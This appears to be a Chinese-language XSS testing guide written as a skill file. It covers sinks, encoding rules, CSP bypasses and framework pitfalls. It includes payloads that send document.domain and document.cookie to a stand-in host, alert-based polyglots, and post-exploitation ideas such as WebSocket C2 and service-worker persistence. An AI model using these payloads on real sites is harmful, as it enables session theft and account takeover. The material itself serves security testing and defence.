---
name: xss
description: XSS 测试，涵盖反射型、存储型和 DOM 型向量及 CSP 绕过技术
---

# XSS

Cross-site scripting（跨站脚本攻击，XSS）之所以持续存在，是因为上下文、解析器和框架边界十分复杂。应将每个受用户影响的字符串视为不可信，直到它针对确切的目标插槽（sink）进行了严格编码，并由运行时策略（CSP/Trusted Types）保护。

## 攻击面

**类型**
- 跨 Web/移动/桌面客户端的反射型、存储型和 DOM 型 XSS

**上下文**
- HTML、属性、URL、JS、CSS、SVG/MathML、Markdown、PDF

**框架**
- React/Vue/Angular/Svelte 的插槽（sink）、模板引擎、SSR/ISR

**需要绕过的防御**
- CSP/Trusted Types、DOMPurify、框架自动转义

## 注入点

**服务端渲染**
- 模板（Jinja/EJS/Handlebars）、SSR 框架、邮件/PDF 渲染器

**客户端渲染**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`、模板字面量
- `dangerouslySetInnerHTML`、`v-html`、`$sce.trustAsHtml`、Svelte `{@html}`

**URL/DOM**
- `location.hash`/`search`、`document.referrer`、base href、`data-*` 属性

**事件/处理器**
- `onerror`/`onload`/`onfocus`/`onclick` 和 `javascript:` URL 处理器

**跨上下文**
- postMessage 载荷、WebSocket 消息、local/sessionStorage、IndexedDB

**文件/元数据**
- 图片/SVG/XML 名称和 EXIF、服务端/客户端处理的 Office 文档

## 上下文编码规则

- **HTML 文本**：编码 `< > & " '`
- **属性值**：编码 `" ' < > &` 并确保属性被引号包围；避免无引号属性
- **URL/JS URL**：编码并验证协议（白名单 https/mailto/tel）；禁止 javascript/data
- **JS 字符串**：转义引号、反斜杠、换行符；优先使用 `JSON.stringify`
- **CSS**：避免注入到 style 中；清理属性名/值；注意 `url()` 和 `expression()`
- **SVG/MathML**：视为活动内容；许多标签通过 onload 或动画事件执行

## 关键漏洞

### DOM XSS

**来源**
- `location.*`（hash/search）、`document.referrer`、postMessage、存储、service worker 消息

**插槽（Sink）**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`、`document.write`
- `setAttribute`、带字符串的 `setTimeout`/`setInterval`
- `eval`/`Function`、带 blob URL 的 `new Worker`

**脆弱模式**
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
利用：`?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

### Mutation XSS（突变型 XSS）

利用解析器修复将看似安全的标记变形为可执行代码（例如 noscript、畸形标签）：
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

### 模板注入

服务端或客户端模板执行表达式（AngularJS 遗留、Handlebars helpers、lodash 模板）：
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

### CSP 绕过

- 弱策略：缺少 nonce/hash、通配符、允许 `data:` `blob:`、允许内联事件
- Script gadgets：JSONP 端点、暴露函数构造器的库
- Import maps 或 modulepreload 宽松策略
- Base 标签注入重定向相对脚本 URL
- 使用允许域名的动态模块导入

### Trusted Types 绕过

- 自定义策略返回未清理的字符串；滥用策略白名单
- Trusted Types 未覆盖的插槽（CSS、URL 处理器）通过 gadgets 绕过

## 多语言载荷（Polyglot Payloads）

为每种上下文维护一组紧凑的载荷：
- **HTML 节点**：`<svg onload=alert(1)>`
- **带引号属性**：`" autofocus onfocus=alert(1) x="`
- **无引号属性**：`onmouseover=alert(1)`
- **JS 字符串**：`"-alert(1)-"`
- **URL**：`javascript:alert(1)`

## 框架特定

### React

- 主要插槽：`dangerouslySetInnerHTML`
- 次要插槽：从未受信任的输入设置事件处理器或 URL
- 绕过模式：通过库传递未清理的 HTML；使用 innerHTML 的自定义渲染器

### Vue

- 插槽：`v-html` 和动态属性绑定
- SSR 水合不匹配可能重新解释内容

### Angular

- 遗留表达式注入（1.6 版本前）
- 滥用 `$sce` 信任 API 将攻击者内容加入白名单

### Svelte

- 插槽：`{@html}` 和动态属性

### Markdown/富文本

- 渲染器通常允许 HTML 透传；插件可能重新启用原始 HTML
- 在渲染后清理；禁止内联 HTML 或限制为安全的白名单

## 特殊上下文

### 邮件

- 大多数客户端会剥离脚本但保留 CSS/远程内容
- 仅在相关时使用 CSS/URL 技巧；避免假设 JS 可执行

### PDF 和文档

- PDF 引擎可能在注释或链接中执行 JS
- 测试链接中的 `javascript:` 和提交操作

### 文件上传

- SVG/HTML 上传以 `text/html` 或 `image/svg+xml` 提供时可内联执行
- 验证 Content-Type 和 `Content-Disposition: attachment`
- 混合 MIME 和嗅探绕过；确保启用了 `X-Content-Type-Options: nosniff`

## 后利用

- 会话/令牌窃取：优先使用 fetch/XHR 而图片信标以获得可靠性
- 实时控制：带严格命令集的 WebSocket C2
- 持久化：service worker 注册；localStorage/script gadget 重新注入
- 影响：角色劫持、CSRF 链式利用、通过 fetch 进行内部端口扫描、凭证钓鱼覆盖层

## 测试方法

1. **识别来源** - URL/query/hash/referrer、postMessage、存储、WebSocket、服务端 JSON
2. **追踪到插槽** - 映射从来源到插槽的数据流
3. **分类上下文** - HTML 节点、属性、URL、脚本块、事件处理器、JS eval-like、CSS、SVG
4. **评估防御** - 输出编码、清理器、CSP、Trusted Types、DOMPurify 配置
5. **构造载荷** - 每种上下文的极小载荷，包含编码/空白/大小写变体
6. **多通道** - 跨 REST、GraphQL、WebSocket、SSE、service worker 测试

## 验证

1. 提供极小载荷和上下文（插槽类型），附带前后 DOM 或网络证据
2. 必要时证明跨浏览器执行，或解释解析器特定行为
3. 展示对声明的防御措施（清理设置、CSP/Trusted Types）的绕过并提供证据
4. 量化超越 alert 的影响：访问的数据、执行的操作、实现的持久化

## 误报

- 反射内容在确切上下文中被安全编码
- 带有 nonce/hash 且无内联/事件处理器的 CSP
- 在插槽上强制执行 Trusted Types；DOMPurify 处于严格模式且配置了 URI 白名单
- 脚本上下文已禁用（无 HTML 透传、强制安全 URL 协议）

## 影响

- 会话劫持和凭证窃取
- 通过令牌窃取实现账户接管
- CSRF 链式利用进行状态变更操作
- 恶意软件分发和钓鱼攻击
- 通过 service worker 实现持久化控制

## 专业建议

1. 从上下文分类开始，而不是暴力构造载荷
2. 使用 DOM 检测记录插槽使用情况；这能揭示意外的数据流
3. 为每种上下文维护一个精选的小型载荷集，并通过编码进行迭代
4. 通过配置检查和负面测试来验证防御措施
5. 优先使用有影响力的 PoC（数据窃取、CSRF 链）而不是弹窗
6. 将 SVG/MathML 视为一等活动内容；单独测试
7. 在不同传输和渲染路径下重新运行测试（SSR vs CSR vs 水合）
8. 将 CSP/Trusted Types 作为功能进行测试：尝试违反策略并记录违规报告

## 总结

上下文 + 插槽决定执行。针对确切的上下文进行编码，使用 CSP/Trusted Types 在运行时验证，并验证每个备选渲染路径。小载荷配合强证据胜过载荷目录。
